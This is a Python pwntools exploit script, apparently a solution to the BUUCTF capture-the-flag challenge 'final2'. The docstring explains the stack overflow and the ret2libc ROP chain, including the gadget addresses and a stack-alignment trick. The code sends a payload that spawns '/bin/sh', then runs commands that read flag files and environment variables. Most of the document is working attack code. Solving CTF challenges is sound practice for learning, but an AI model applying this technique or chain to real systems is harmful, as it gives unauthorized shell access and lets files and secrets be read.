#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
final2 (BUUCTF) — stack overflow -> ret2libc system("/bin/sh")

Vuln:
  main():
    scanf("%s", &command)            # command: global @ 0x601079 (bss)
    read(0, buf, 0x30)               # buf: 16-byte stack buffer -> 32-byte overflow
    valuable() -> system("/bin/date")

  - read(0, buf, 0x30) reads 48 bytes into a 16-byte buffer.
    Offset to saved RIP = 24 (16 buf + 8 saved rbp).
    ROP space after RIP = 16 bytes (2 qwords) -> exactly 3 gadget slots.

  - No "/bin/sh" string in binary -> plant it into global `command`
    via the earlier scanf("%s").

  - No "pop rdi; ret"?  It exists at 0x400823 (tail of __libc_csu_init,
    "pop r15"=41 5f, so 0x400823 = 5f c3 = pop rdi; ret).

  - ALIGNMENT: ret-ing straight to system@plt leaves rsp%16==0 at system
    entry -> movaps crash.  Instead ret into the "call system" instruction
    inside valuable() @ 0x4006f4; the real `call` pushes a return address,
    giving rsp%16==8 at system entry (correct ABI alignment).

Offsets/addresses (PIE off, base 0x400000):
  pop rdi; ret = 0x400823
  call system  = 0x4006f4   (valuable: ... call _system)
  command      = 0x601079   (global, scanf "%s" target)
  system@plt   = 0x400590
"""
from pwn import *

context(arch='amd64', os='linux', log_level='info')

# ---- remote target (BUUCTF / CTF2 SSL) ----
HOST = "127.0.0.1"   # <-- fill in real host
PORT = 9997          # <-- fill in real port

# ---- constants ----
POP_RDI  = 0x400823
CALL_SYS = 0x4006f4
COMMAND  = 0x601079

def build_payload():
    # 16 junk + 8 saved-rbp + [pop rdi; ret] + [&"/bin/sh"] + [call system]
    return b'A' * 16 + b'B' * 8 + p64(POP_RDI) + p64(COMMAND) + p64(CALL_SYS)

def exploit(io):
    payload = build_payload()
    assert len(payload) == 0x30, hex(len(payload))

    # one-shot: scanf("%s") consumes "/bin/sh\n" into `command`,
    # then read(0, buf, 0x30) consumes the 48-byte overflow payload.
    io.send(b'/bin/sh\n' + payload)

    # drive the spawned shell
    io.sendline(b'id')
    io.sendline(b'cat /flag* /home/*/flag* 2>/dev/null; env | grep -i flag')
    io.interactive()

if __name__ == '__main__':
    if len(sys.argv) > 1 and sys.argv[1] == 'local':
        io = process('./pwn')
    else:
        io = remote(HOST, PORT, ssl=True, sni=HOST)
    exploit(io)
